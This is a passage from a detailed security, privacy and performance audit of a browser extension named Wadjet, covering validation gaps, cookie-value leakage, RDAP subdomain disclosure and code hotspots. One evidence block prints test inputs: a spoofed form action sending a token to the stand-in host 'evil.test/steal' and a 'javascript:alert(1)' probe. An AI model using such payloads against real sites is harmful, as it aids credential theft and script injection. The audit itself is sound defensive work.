  1. Unlike `resources` and `privacyLinks` (which enforce `sanitizeSafeHttpUrl`), `validateDetectedForm` (`message-validation.ts:164, 198, 219`) validates `actionUrl`, `previousActionUrl`, and `alternateDestinations` with generic `safeStr`. A compromised content script can pass arbitrary schemes (`javascript:alert(1)`), embedded credentials (`user:pass@`), query strings, and fragments into stored `SiteScanReport` objects. (React text rendering prevents immediate XSS in `DetailedReportView.tsx`, but this breaks defense-in-depth and risks future href regressions or credential retention in `chrome.storage.session`.)
  2. `rdap.ts:270`, `safe-browsing.ts:228`, and `urlhaus.ts:227` call `await response.json()` directly with zero byte limit on the HTTP response body. Because RDAP follows redirects to arbitrary TLD registry servers worldwide, a malicious or misconfigured server can stream a multi-hundred-MB payload within the 5s timeout window, causing service-worker memory exhaustion/crash.
- **Evidence:** Empirical output from `validatePageSnapshot`:
  ```text
  Validated spoofed form actionUrl:             https://user:pass@evil.test/steal?token=SECRET#frag
  Validated spoofed form previousActionUrl:     javascript:alert(1)
  Validated spoofed form alternateDestinations: [ 'https://user:pass@other.test/?secret=1' ]
  ```
- **Technical Impact:** Weakened trust boundary validation on untrusted renderer inputs and potential service-worker OOM DoS from untrusted external API responses.
- **Business Impact:** Service-worker instability or accidental credential/query-string retention in volatile session state.
- **Recommended Remediation:** Validate `actionUrl`, `previousActionUrl`, and `alternateDestinations` in `validateDetectedForm` to permit only sanitized `http:`/`https:` origin+pathname URLs or the fixed sentinel string `'javascript:[handler]'` (or explicit non-HTTP scheme label). Add a shared bounded JSON reader helper in `api-guard.ts` enforcing a strict byte ceiling (e.g., 256 KB–512 KB via `Content-Length` pre-check and streaming `ReadableStream` byte counter) before `JSON.parse`.
- **Regression Test Recommendation:** Add unit tests verifying `validatePageSnapshot` strips credentials/queries/fragments from `forms[*].actionUrl` and rejects `javascript:alert(1)` in `previousActionUrl`, and verifying `api-guard.ts` rejects >512 KB responses cleanly as `error`.

---

### `MED-SEC-007` — Inherent MV3 Security Constraints: Plaintext API Keys in `chrome.storage.local`, Broad `connect-src`, and Domain-Wide Session Bypass Scope

- **Severity:** Low
- **Classification:** Potential vulnerability / Risk acceptance item
- **Category:** Security — Storage, CSP & Bypass Scoping
- **Location:** [storage.ts](file:///d:/Mohamed/wadjet/src/shared/storage.ts#L101), [manifest.json](file:///d:/Mohamed/wadjet/public/manifest.json#L58), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L505), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L724-L732)
- **Description:**
  1. Optional `safeBrowsingApiKey` and `urlhausAuthKey` are stored in plaintext JSON inside `chrome.storage.local`. While standard in MV3 (which lacks OS keychain APIs), any process or backup with read access to the browser profile directory can extract user API keys.
  2. Extension CSP `connect-src 'self' https:` allows extension pages and the service worker to connect to any HTTPS origin (required by RDAP redirects to regional RIRs). If an XSS bug were ever introduced in an extension UI page, CSP would not restrict HTTPS exfiltration.
  3. Clicking "Proceed Anyway" on `warning.html` adds the entire `registrableDomain` to `sessionBypassDomains` (`navigation-monitor.ts:730`), suppressing all subsequent warning interstitials for *every* subdomain, path, and threat category (including new confirmed malware hits) on that domain for the entire session.
- **Evidence:** `navigation-monitor.ts:505` checks `!sessionBypassDomains.has(regDomain)` without scoping to hostname or verdict severity (`confirmed_threat` vs heuristic).
- **Technical Impact:** Local profile compromise exposes API keys; broad bypass scope can suppress later unrelated critical threats on shared domains.
- **Business Impact:** Elevated enterprise risk profile for shared corporate endpoints or multi-app root domains.
- **Recommended Remediation:** Scope session bypasses to exact `(hostname, isConfirmedThreat)` or `(origin, findingId)` with a shorter TTL (e.g. 15–30 minutes); explicitly advise enterprise users in Settings/docs to restrict Google Safe Browsing API keys by API scope and quota; document plaintext local-storage key trade-offs clearly.
- **Regression Test Recommendation:** Test that bypassing a heuristic warning on `a.shared.example` does not suppress a `confirmed_threat` Safe Browsing alert on `b.shared.example`.

---

## 4. Privacy Compliance Assessment

### 4.1 Privacy Guarantee Verification Matrix

| Privacy Guarantee | Status | Evidence | Findings |
| --- | :---: | --- | --- |
| **Zero accounts, zero telemetry, zero analytics** | **Verified** | Full scan of all 54 `src/` files confirms zero analytics SDKs, zero user IDs, zero crash reporters, and zero outbound calls in default config. Live Chromium E2E confirmed `externalRequests.length === 0`. | None |
| **Form privacy: zero access to `.value`, `.defaultValue`, `.files`, or `FormData`** | **Verified** | Static regex scan across `src/` confirms zero `.value`/`.defaultValue`/`.files`/`FormData` accesses in `content/`, `security/`, `background/`, `privacy/` (only `SettingsView.tsx` reads Wadjet's own settings `<input>` values). Verified by getter spy tests (`tests/privacy-safeguards-and-security.test.ts:12-74`) and E2E (`e2e/wadjet-extension.spec.ts:299-363`). | None (regression risk noted below) |
| **Form privacy: only structural metadata inspected & no form value transmission** | **Verified** | `form-analyzer.ts:112-141` reads only `type`, `autocomplete`, `name`, `id`, `placeholder`, `aria-label`, `action`, `formaction`, `method`, `enctype`. `placeholder`/`aria-label` are classified locally into enums and discarded. | None |
| **Cookie privacy: cookie names only, never cookie values** | **Failed** | `cookie-analyzer.ts:196` falls back to `part` when a `document.cookie` entry contains no `=`. Nameless cookies (`document.cookie = "SECRET_VAL"`) leak raw values into `accessibleCookieNames`, `chrome.storage.session`, and `PrivacyDashboardView.tsx`. | **`MED-PRIV-001`** |
| **Cookie privacy: no privileged `cookies` permission / no `HttpOnly` access** | **Verified** | `cookies` is absent from `public/manifest.json`, `dist-firefox/manifest.json`, and `dist-safari/manifest.json`; enforced by `build-extension.mjs:181` and `privacy-safeguards-and-security.test.ts:220`. | None |
| **Browsing-state privacy: zero browsing history in `chrome.storage.local`** | **Verified** | `storage.ts:30-68` enforces strict allowlist `ALLOWED_SETTINGS_KEYS` under `wadjet_user_settings_v1`. Zero other writes to `chrome.storage.local`, `localStorage`, `sessionStorage`, or `IndexedDB` exist anywhere in `src/`. Verified in unit tests and Chromium E2E (`e2e/wadjet-extension.spec.ts:453-470`). | None |
| **Browsing-state privacy: volatile `chrome.storage.session` (`TRUSTED_CONTEXTS`), tab/navigation/SW/clear cleanup** | **Partially Verified** | `TRUSTED_CONTEXTS` lock implemented (`storage.ts:126`), and tab-close, `about:blank` navigation, SW restart recovery, and Clear Data pass unit & E2E tests. **However**, `scanTab` has an async write-after-delete TOCTOU race (`navigation-monitor.ts:454-476`), `tabs.onReplaced` is unhandled, and top-level `hardenVolatileSessionStorage()` is unawaited. | **`MED-PRIV-003`** |
| **Network privacy: zero external requests in Local-Only Mode** | **Verified** | `DEFAULT_USER_SETTINGS` disables RDAP, URLhaus, and Safe Browsing; `scan-orchestrator.ts:118-139` skips all fetches when disabled; verified by Vitest spy (`integration-lifecycle-and-privacy.test.ts:318-327`) and Chromium E2E (`e2e/wadjet-extension.spec.ts:426`). | None |
| **Network privacy: zero API credentials in content scripts** | **Verified** | `message-validation.ts:389-430, 459-461` blocks content scripts from `WADJET_GET_SETTINGS`; `WADJET_GET_CONTENT_PREFS` returns strictly `{ autoScan, sensitiveFormWarnings }`; `build-extension.mjs:290-299` verifies `content.js` contains zero API-key identifiers. | None |
| **Network privacy: opt-in data minimization & accurate consent disclosure** | **Failed** | RDAP leaks multi-tenant subdomains on private suffixes (`secret-project-tenant.github.io`) despite disclosing *"Subdomains... are never sent"*; RDAP uses `redirect: 'follow'` before checking targets; Safe Browsing sends full query strings (`?token=...`) without explicit UI/doc disclosure. | **`MED-PRIV-002`**, **`MED-SEC-002`** |
| **Network privacy: no sensitive URL/secret leakage in logs or error messages** | **Partially Verified** | `logger.ts:52-68` redacts `scheme://` URLs, emails, Bearer tokens, JWTs, `AIza` keys, `key=`/`secret=` patterns, card-like digits, IPv4, and IPv6, and suppresses `info` in prod. However, bare host/path strings without a URL scheme and standalone `urlhausAuthKey` strings without a `key=` prefix are not redacted. | **`MED-PRIV-003`** (logging note) |

### 4.2 Detailed Privacy Findings

#### `MED-PRIV-001` — Nameless Cookies Leak Raw Cookie Values as Cookie Names

- **Severity:** High
- **Classification:** Confirmed defect
- **Category:** Privacy — Cookie Privacy Violation
- **Location:** [cookie-analyzer.ts](file:///d:/Mohamed/wadjet/src/privacy/cookie-analyzer.ts#L188-L202), [message-validation.ts](file:///d:/Mohamed/wadjet/src/shared/message-validation.ts#L248-L258)
- **Description:** Per RFC 6265 / browser cookie implementations (including Chromium), `document.cookie = "token_value_without_equals"` sets a nameless cookie whose **value** is serialized directly into `document.cookie` without an `=` delimiter. In `extractCookieNamesOnly`, line 196 executes:
  ```ts
  const eqIndex = part.indexOf('=');
  const name = (eqIndex >= 0 ? part.slice(0, eqIndex) : part).trim();
  ```
  When `eqIndex === -1`, the code treats the raw cookie **value** as a cookie name. `validateSnapshotCookieNames` (`message-validation.ts:253`) only rejects entries containing `=` or `;`, allowing the raw value straight into `SiteScanReport`, `chrome.storage.session`, and `PrivacyDashboardView.tsx:550`.
- **Evidence:** Empirical execution:
  ```text
  Input:  '_ga=GA1.2.12345; SECRET_NAMELESS_COOKIE_VALUE_XYZ; session=hidden'
  Output: [ '_ga', 'SECRET_NAMELESS_COOKIE_VALUE_XYZ', 'session' ]
  Leaked nameless cookie value?: true
  ```
- **Technical Impact:** Raw client-side cookie values are extracted, transmitted across runtime messaging, stored in session memory, and displayed in UI.
- **Business Impact:** Direct violation of a stated non-negotiable privacy guarantee (*"Cookie names only, never cookie values"*).
- **Recommended Remediation:** Change `cookie-analyzer.ts:195-199` to skip any entry without a non-empty name before `=` (`if (eqIndex <= 0) continue; const name = part.slice(0, eqIndex).trim();`).
- **Regression Test Recommendation:** Add a test in `tests/privacy-and-trackers.test.ts` passing `'_ga=123; NAMELESS_SECRET_VALUE; =EMPTY_NAME_SECRET; theme=dark'` and asserting `extractCookieNamesOnly` returns strictly `['_ga', 'theme']`.

---

#### `MED-PRIV-002` — RDAP Leaks Multi-Tenant Subdomains on Private Suffixes & Safe Browsing Sends Full Query Strings Without Explicit Disclosure

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Privacy — Network Data Minimization & Consent Accuracy
- **Location:** [scan-orchestrator.ts](file:///d:/Mohamed/wadjet/src/background/scan-orchestrator.ts#L119-L138), [rdap.ts](file:///d:/Mohamed/wadjet/src/integrations/rdap.ts#L220-L264), [safe-browsing.ts](file:///d:/Mohamed/wadjet/src/integrations/safe-browsing.ts#L188), [safe-browsing.ts](file:///d:/Mohamed/wadjet/src/integrations/safe-browsing.ts#L215), [SettingsView.tsx](file:///d:/Mohamed/wadjet/src/settings/SettingsView.tsx#L263-L268), [SettingsView.tsx](file:///d:/Mohamed/wadjet/src/settings/SettingsView.tsx#L341-L346)
- **Description:**
  1. `url-analyzer.ts:576` extracts `registrableDomain` using `tldts` with `{ allowPrivateDomains: true }`, which intentionally returns `secret-project-tenant.github.io` for phishing/form isolation. However, `scan-orchestrator.ts:120` passes that private-suffix tenant hostname directly to `checkRdap()`. As empirically confirmed, Wadjet issues `GET https://rdap.org/domain/secret-project-tenant.github.io`, disclosing the user's specific GitHub Pages / Cloudflare Pages / Vercel / S3 tenant subdomain to `rdap.org` (violating `SettingsView.tsx:266` and `docs/API_INTEGRATIONS.md:37`: *"Subdomains... are never sent"*) and reliably returning HTTP 404 (`status: 'unavailable'`), falsely degrading `scanCoverage` to `incomplete`.
  2. When Google Safe Browsing is enabled, `safe-browsing.ts:215` sends `normalizedUrl` including full `?query=params` (which frequently contain OAuth codes, magic-link tokens, email addresses, search queries, and document IDs) and retains the full URL as the RAM cache key (`sb:${normalizedUrl}`) for 15 minutes. Neither `SettingsView.tsx:342-346` nor `docs/API_INTEGRATIONS.md:49` warns users that query strings are transmitted to Google.
- **Evidence:** Empirical execution:
  ```text
  RDAP queried URL for github.io tenant: [ 'https://rdap.org/domain/secret-project-tenant.github.io' ] status: unavailable
  ```
- **Technical Impact:** Unnecessary disclosure of tenant subdomains to RDAP and potential transmission of sensitive query parameters to Google Safe Browsing without clear disclosure.
- **Business Impact:** Contradicts documented privacy-minimization commitments and causes systematic RDAP failures on modern PaaS-hosted sites.
- **Recommended Remediation:** For RDAP, either query only the ICANN registrable domain (`parseDomain(hostname, { allowPrivateDomains: false }).domain`) or skip RDAP cleanly on `urlInfo.isPrivateSuffixHost` with an explicit informational explanation that shared-host tenant age is unavailable via RDAP. For Safe Browsing, explicitly disclose in `SettingsView.tsx` and `API_INTEGRATIONS.md` that URL paths and query parameters are sent (or offer a privacy-hardened option to strip query parameters / use Safe Browsing hash-prefix Update/v5 APIs), and hash `cacheKey` (SHA-256) instead of storing raw URLs as cache map keys.
- **Regression Test Recommendation:** Add tests asserting RDAP never sends tenant subdomains for `*.github.io` / `*.pages.dev` / `*.vercel.app` and never leaves `scanCoverage` degraded on benign PaaS sites.

---

#### `MED-PRIV-003` — Session Cleanup TOCTOU Race, Missing `tabs.onReplaced` Cleanup, and Private-Host / Logger Edge Cases

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Privacy — Browsing-State Lifecycle & Defense-in-Depth
- **Location:** [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L454-L477), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L833-L959), [url-analyzer.ts](file:///d:/Mohamed/wadjet/src/security/url-analyzer.ts#L479-L507), [logger.ts](file:///d:/Mohamed/wadjet/src/shared/logger.ts#L10-L35)
- **Description:**
  1. In `scanTab` (`navigation-monitor.ts:454-476`), after `await isTabStillOnSameDocument(...)` resolves, `setBounded(tabReports, ...)` and `await writeSessionItem('tab:' + tabId, sessionRec)` run without re-checking `tabNavEpochs` synchronously after the `await` or after `writeSessionItem`. Because `invalidateTabState` invokes `void removeSessionItem(...)` unawaited (`line 173`), a tab close or navigation occurring during those async boundaries can result in `writeSessionItem` or `handleRealTimeAlerts` (`warning:${token}`) completing *after* `removeSessionItem`, leaving orphaned visited-site data in `chrome.storage.session`.
  2. `registerNavigationListeners()` does not subscribe to `chrome.tabs.onReplaced`. When Chrome swaps a prerendered tab ID, the old tab ID's RAM and `chrome.storage.session` records are not cleaned up until LRU eviction or browser exit.
  3. `isPrivateOrLocalHost` (`url-analyzer.ts:479-507`) returns `false` for non-canonicalized IPv6 unspecified/loopback literals (`0:0:0:0:0:0:0:0`, `0000:0000:0000:0000:0000:0000:0000:0001`) and multicast/reserved IPv4 (`224.0.0.0/4`, `240.0.0.0/4`) when called directly without prior WHATWG URL canonicalization.
  4. `logger.ts:10-20` redacts full `scheme://` URLs and `key=...` patterns, but not bare host/path strings without schemes or standalone `urlhausAuthKey` values.
- **Evidence:** Verified directly in code (`navigation-monitor.ts:454-477, 833-959`) and empirically (`isPrivateOrLocalHost("0:0:0:0:0:0:0:0") === false`, `isPrivateOrLocalHost("0000:0000:0000:0000:0000:0000:0000:0001") === false`).
- **Technical Impact:** Transient retention of closed/navigated tab reports or warning tokens in `chrome.storage.session` under rapid navigation races or prerendered tab swaps.
- **Business Impact:** Weakens deterministic volatile cleanup guarantees under high-concurrency browsing.
- **Recommended Remediation:** Re-check `(tabNavEpochs.get(tabId) ?? 0) === startEpoch && !controller.signal.aborted` immediately before `setBounded`, immediately after `await writeSessionItem` (removing the key if stale), and before creating warnings in `handleRealTimeAlerts`. Register `api.tabs?.onReplaced?.addListener((_, removedTabId) => invalidateTabState(removedTabId))`. Canonicalize IPv6 hextets (expanding `::` to 8 16-bit integers) in `isPrivateIpv6`.
- **Regression Test Recommendation:** Add an integration test simulating `invalidateTabState(tabId)` firing while `storage.session.set` is pending, asserting the session store ends completely empty for that tab, plus a test for `tabs.onReplaced` and expanded IPv6 private literals.

### 4.3 Privacy Regression Risks

Future code modifications pose four primary privacy regression vectors:
1. **Content-script form refactoring:** Any future change replacing `getAttribute(...)` with DOM property access (`el.value`, `el.defaultValue`, `new FormData(form)`) would silently violate zero-value capture; currently only a unit test catches `.value`/`.files`, not ESLint (`no-restricted-properties` in `eslint.config.mjs` bans `innerHTML`, not `.value`/`.files`/`FormData` in `src/content/**`).
2. **Settings storage expansion:** Adding new keys to `ALLOWED_SETTINGS_KEYS` (`storage.ts:10`) without privacy review (e.g., per-site allowlists/bypasses persisted to `chrome.storage.local`) would leak visited domains to disk.
3. **UI telemetry/error reporting:** `ErrorBoundary.tsx` logs via `safeLogger`, which is safe today, but adding external crash reporting or printing raw `componentStack` / URLs would violate zero telemetry.
4. **External integration additions:** Adding new hosts to `ALLOWED_EXTERNAL_API_HOSTS` without per-integration data minimization (registrable domain vs hostname vs full URL) could leak full URLs/paths/queries.

---

## 5. Scalability and Performance Assessment

### 5.1 Bounded Resource Controls Inventory

| Resource / Structure | Configured Bound | Location | Assessment |
| --- | --- | --- | --- |
| Tracked tabs in RAM Maps | `100` (LRU via `setBounded`) | `constants.ts:131`, `navigation-monitor.ts:97` | Bounded; `tabReports` eviction cleans `storage.session` (`line 462`). |
| Pending warnings | `30` (LRU + 15m TTL) | `constants.ts:128-129`, `navigation-monitor.ts:511` | Bounded; eviction cleans `storage.session`. |
| Session bypasses | `50` (FIFO) | `constants.ts:130`, `navigation-monitor.ts:726` | Bounded. |
| Threat-intel RAM cache | `250` (LRU + 15m/30m TTL) | `api-guard.ts:10` | Bounded; verified in `performance.test.ts`. |
| External API rate limit | `30 req / 60s` per host | `api-guard.ts:14-15` | Bounded sliding window. |
| External API timeout | `5,000 ms` + `AbortSignal` | `constants.ts:127`, `api-guard.ts:124` | Bounded latency; **missing response byte cap** (`MED-SEC-006`). |
| Redirect hops per tab | `20` | `navigation-monitor.ts:843` | Bounded. |
| Snapshot forms / controls / orphans | `50` forms / `250` per form / `400` orphans | `form-analyzer.ts:10-12` | Bounded. |
| Snapshot resources / cookies / links / scripts | `450` res / `200` cookies / `1500` anchors / `80` inline scripts (×20 KB) / `100` iframes | `tracker-analyzer.ts:38-40, 62`, `message-validation.ts:49-52` | Bounded; inline script scan can read up to `1.6 MB` of JS text per snapshot. |
| `MutationObserver` batch node cap | `200` added nodes per callback | `content/index.ts:24, 146` | Bounded per batch, but **up to 400 `querySelector` calls per batch** (`MED-PERF-001`). |

### 5.2 Empirical Profiling & Benchmarks

1. **Bundle Footprint (`npm run build`):**
   - `dist/background.js`: **351.23 KB** (102.10 KB gzip; largest PSL trie literal = 157,881 bytes / 45.2%)
   - `dist/content.js`: **166.78 KB** (60.77 KB gzip; largest PSL trie literal = 50,723 bytes / 30.7%) — injected at `document_start` into every HTTP/HTTPS tab!
   - `dist/assets/index-*.js`: **233.89 KB** (73.23 KB gzip) — React 19 + Lucide icons
   - Total `dist/`: **912.3 KB** across 25 files.
2. **Vitest Performance Suite Execution (`tests/performance.test.ts`):**
   - Large DOM benchmark (3,000+ nodes, 70 forms, 600 third-party resources): ran in **`1500ms`** total in Vitest (`expect(elapsedMs).toBeLessThan(1500)` — razor-edge of CI flakiness).
   - Isolated jsdom profiling breakdown (2,000 divs + 2,000 links + 70 forms + 600 images):
     - `analyzeDocumentForms`: **`127.7 ms`** (dominant hotspot — executes `form.querySelectorAll` + `doc.querySelectorAll('[form="..."]')` + `form.querySelectorAll('button[formaction]')` + `doc.querySelectorAll('button[form="..."][formaction]')` for every form up to 50!)
     - `collectPageResources`: `14.6 ms`
     - `collectPrivacyPolicyLinks`: `12.2 ms`
     - `collectScriptIndicators`: `8.5 ms`
     - `runSiteScan` (background analyzers + scoring): `59.5 ms` (includes full snapshot rebuild).
3. **Regex ReDoS Check (`logger.ts`):** `sanitizeForLog` on a 10 KB adversarial digit-space string (`'1 '.repeat(5000) + 'X'`) executed in **`0.25 ms`** (no catastrophic backtracking).

### 5.3 Performance Findings

#### `MED-PERF-001` — Heavy `document_start` Content Script, Expensive `MutationObserver`, Redundant Multi-Pass Scans, and Wasted Aborted Work

- **Severity:** Medium
- **Classification:** Optimization opportunity / Scalability concern
- **Category:** Performance & Scalability
- **Location:** [content/index.ts](file:///d:/Mohamed/wadjet/src/content/index.ts#L78-L186), [form-analyzer.ts](file:///d:/Mohamed/wadjet/src/content/form-analyzer.ts#L143-L212), [tracker-analyzer.ts](file:///d:/Mohamed/wadjet/src/content/tracker-analyzer.ts#L102-L119), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L384-L421), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L909-L921)
- **Description:** Five measurable scalability bottlenecks affect real-world browser workloads:
  1. **Duplicated PSL in `document_start` Content Script:** `content.js` is 166.78 KB because `form-analyzer.ts` and `tracker-analyzer.ts` bundle `tldts` via `url-analyzer.ts`. Every tab navigation synchronously parses and executes 166.8 KB before page HTML parsing begins.
  2. **`MutationObserver` Main-Thread Churn & Missing Disable Teardown:** On reactive SPAs (Gmail, Slack, X, infinite-scroll feeds), `hasRelevantMutation` (`content/index.ts:113-153`) runs up to `200 × 2 = 400` full subtree `el.querySelector(...)` calls per mutation callback, and continues executing those DOM queries even when `autoScanEnabled` is toggled `false` (`updateContentPreferences` at line 215 never disconnects `observer` or clears `scanTimer`).
  3. **2–3× Redundant Scans Per Page Load:** Normal navigations trigger `WADJET_PAGE_SNAPSHOT` on `DOMContentLoaded` (`content/index.ts:101`), followed by `webNavigation.onCompleted` (`navigation-monitor.ts:916`) after `inFlightScans` has already cleared, followed by another `WADJET_PAGE_SNAPSHOT` from React/SPA hydration mutations (`content/index.ts:160`). Each pass rebuilds the full DOM snapshot, re-runs all analyzers, and rewrites `chrome.storage.session`.
  4. **Redundant DOM Traversals & Unbounded Intermediate Allocations:** `tracker-analyzer.ts` queries `a[href]` twice (`lines 181, 285`) and `iframe[src]` three times (`tracker-analyzer.ts:105, 267`, `form-analyzer.ts:291`). `collectPageResources` (`lines 102-119`) wraps full `NodeList` results in `Array.from(...).slice(0, N)` instead of indexed loops, allocating temporary arrays for thousands of DOM elements before capping. `form-analyzer.ts:167-209` issues 2 document-wide `querySelectorAll` queries per form (`100` document scans for 50 forms).
  5. **Wasted Work on Aborted Scans:** `navigation-monitor.ts:384-395` and `410-421` invoke a full `runSiteScan()` even after detecting `controller.signal.aborted || epoch !== startEpoch`, burning CPU during rapid navigation only to discard the return value.
- **Technical Impact:** Elevated main-thread latency on large SPAs, redundant CPU/RAM churn across concurrent tabs, and elevated service-worker wake time.
- **Business Impact:** Perceptible page-load sluggishness on heavy SaaS/social web apps and higher battery consumption.
- **Recommended Remediation:**
  1. Replace `Array.from(doc.querySelectorAll(...)).slice(0, N)` with indexed `for` loops; combine `a[href]` and `iframe[src]` scans into single passes; pre-index `[form]` elements once per document in `analyzeDocumentForms` instead of querying the whole document per form.
  2. In `content/index.ts`, guard `MutationObserver` early when `!autoScanEnabled && !sensitiveFormWarningsEnabled`, use `requestIdleCallback` (with timeout fallback) for snapshot scheduling, and skip redundant snapshots when a lightweight structural fingerprint (URL + form count + resource count + cookie count) is unchanged.
  3. In `navigation-monitor.ts`, return a lightweight cancelled/aborted sentinel or cached stub instead of running `runSiteScan()` when already aborted, and coalesce `onCompleted` when a fresh content snapshot for the same `(tabId, epoch, url)` just completed within ~1–2 seconds.
  4. Long-term: move `tldts` PSL extraction strictly to `background.js` (or lazy-evaluate cross-domain payment/PSL classification via a slim content-script fast path), cutting `content.js` by >60%.
- **Regression Test Recommendation:** Add a multi-mutation SPA benchmark (1,000 rapid mutations) and a 50-form `[form="id"]` benchmark verifying single-pass O(N) scaling and verifying `autoScan: false` disconnects or short-circuits snapshot scheduling.

---

## 6. Maintainability Assessment

### 6.1 File Size & Complexity Hotspots

| File | LOC | Responsibility Assessment | Refactoring Priority |
| --- | :---: | --- | :---: |
| [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts) | 976 | **God Module:** 9 distinct responsibilities, 13 mutable globals, test-only reset exports | **P2 — High** |
| [url-analyzer.ts](file:///d:/Mohamed/wadjet/src/security/url-analyzer.ts) | 854 | Cohesive (Punycode, scripts, IP/private-host, PSL, URL normalization), but benefits from splitting `punycode.ts` & `ip-utils.ts` | **P3 — Medium** |
| [DetailedReportView.tsx](file:///d:/Mohamed/wadjet/src/report/DetailedReportView.tsx) | 850 | Monolithic React view combining 8 report sections & helper formatters | **P2 — Medium** |
| [form-evaluator.ts](file:///d:/Mohamed/wadjet/src/security/form-evaluator.ts) | 706 | Cohesive pure domain logic; clean helper decomposition | Low |
| [phishing-detector.ts](file:///d:/Mohamed/wadjet/src/security/phishing-detector.ts) | 678 | Cohesive, though `PROTECTED_BRANDS` data table could live in a dedicated data module | Low |
| [PrivacyDashboardView.tsx](file:///d:/Mohamed/wadjet/src/report/PrivacyDashboardView.tsx) | 578 | Large monolithic React view | **P2 — Low** |
| [PopupApp.tsx](file:///d:/Mohamed/wadjet/src/popup/PopupApp.tsx) | 570 | Large view + hosts shared `components/` & `hooks/` used by sibling features | **P2 — Medium** |
| [message-validation.ts](file:///d:/Mohamed/wadjet/src/shared/message-validation.ts) | 562 | Well-structured manual schema validator | Low |
| [risk-engine.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-engine.ts) | 548 | Cohesive pure scoring module | Low |
| [SettingsView.tsx](file:///d:/Mohamed/wadjet/src/settings/SettingsView.tsx) | 518 | Large form view with repeated API-key input blocks | **P3 — Low** |

### 6.2 Architecture & Maintainability Finding

#### `MED-ARCH-001` — God Module (`navigation-monitor.ts`), Duplicated Dead Code, Inverted UI Coupling, and Unused Exports

- **Severity:** Medium
- **Classification:** Architectural concern / Maintainability issue
- **Category:** Architecture & Maintainability
- **Location:** [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L1-L976), [safe-browsing.ts](file:///d:/Mohamed/wadjet/src/integrations/safe-browsing.ts#L138-L186), [DetailedReportView.tsx](file:///d:/Mohamed/wadjet/src/report/DetailedReportView.tsx#L24-L26), [messaging.ts](file:///d:/Mohamed/wadjet/src/shared/messaging.ts#L1), [types/index.ts](file:///d:/Mohamed/wadjet/src/types/index.ts#L1)
- **Description:**
  1. `navigation-monitor.ts` (976 LOC) centralizes almost all background state and side effects in 13 module-level mutable Maps/Sets, requiring `__resetInMemoryVolatileStateForTests` and `__getVolatileStateSizesForTests` production exports for test isolation.
  2. `src/integrations/safe-browsing.ts:164-186` is an **exact copy-pasted duplicate** of lines `138-162` (re-parsing `normalizedUrl` and re-checking `isPrivateOrLocalHost` identically immediately after already returning on failure).
  3. Shared UI components and hooks reside in `src/popup/`, forcing `report/`, `settings/`, and `warning/` to import from `popup/`.
  4. Automated export analysis identified **22 exported symbols unused anywhere in `src/`, `tests/`, or `e2e/`** (e.g., `buildRecommendations`, `analyzeTransportSecurity`, `CertificateAndTransportReport`, `detectOpenRedirectParam`, `detectScriptsInHostname`, `detectUnicodeNormalizationAnomaly`, `parseSafeBrowsingResponse`, `checkAndConsumeRateLimit`, `classifyControlMetadata`, `TRACKER_SIGNATURES`) plus 2 one-line re-export shim files (`src/shared/messaging.ts`, `src/types/index.ts`).
  5. Minor code smell: `src/security/url-analyzer.ts:771` wraps a regex literal unnecessarily in `new RegExp(/^\[[^\]]+\]/)`.
- **Technical Impact:** Increases onboarding friction, raises regression risk when modifying background lifecycle code, and bloats API surface.
- **Business Impact:** Slower engineering velocity and higher maintenance cost as new detection engines or enterprise features are added.
- **Recommended Remediation:** Remove the duplicate block in `safe-browsing.ts:164-186`, decompose `navigation-monitor.ts` into cohesive classes with injected state (removing test-only global reset exports), relocate shared UI primitives/hooks into `src/ui/`, and prune dead exports/shims.
- **Regression Test Recommendation:** Add an ESLint import-boundary rule (e.g., `no-restricted-imports`) enforcing layer direction (`popup`/`report`/`warning`/`settings` -> `ui`/`shared` only) and preventing cross-feature UI imports.

---

## 7. Code Quality & Risk Scoring Assessment

### 7.1 TypeScript, Linting, Formatting, and Static Quality

| Check | Command | Actual Result | Details |
| --- | --- | :---: | --- |
| **TypeScript Strict Mode** | `npm run typecheck` (`tsc --noEmit`) | **PASS** (0 errors) | `strict: true`, `noUnusedLocals`, `noUnusedParameters`, `noFallthroughCasesInSwitch`, `noUncheckedIndexedAccess`; zero explicit `any` across `src/`. |
| **ESLint Security & Quality** | `npm run lint` (`eslint src tests e2e`) | **FAIL** (**5 errors**) | `src/shared/browser-api.ts:77,79` (4× `@typescript-eslint/no-non-null-assertion`), `src/security/url-analyzer.ts:170` (1× `prefer-const`). |
| **Prettier Formatting** | `npm run format:check` | **FAIL** (**10 files**) | Drift in `navigation-monitor.ts`, `submission-monitor.ts`, `safe-browsing.ts`, `PopupApp.tsx`, `connection-security-analyzer.ts`, `phishing-detector.ts`, `url-analyzer.ts`, `browser-api.ts`, `logger.ts`, `integration-lifecycle-and-privacy.test.ts`. |
| **Type Assertions** | Static scan of `src/` | **Moderate** | 46 `as Type` assertions, 6 `as unknown` double-casts (mostly Chrome API/test mocks and `window` guard flag), 3 `eslint-disable-next-line no-control-regex` (all justified). |
| **Error Handling & Logging** | Manual inspection | **Good** | Structured `try/catch` across storage, messaging, and integrations; `safeLogger` used consistently (no stray `console.*` outside `logger.ts`). |
| **Scripts Hygiene** | Manual inspection | **Gap** | `scripts/build-extension.mjs` and `scripts/generate-icons.mjs` are excluded from ESLint, Prettier, and TypeScript checking. |

### 7.2 Independent Audit of the Risk Scoring Engine

#### `MED-SCORE-001` — Incomplete Coverage & Total External Failure Still Award "Low Risk" (83–85/100); Missing Runtime & Config Guardrails

- **Severity:** High
- **Classification:** Confirmed defect
- **Category:** Risk Scoring Correctness
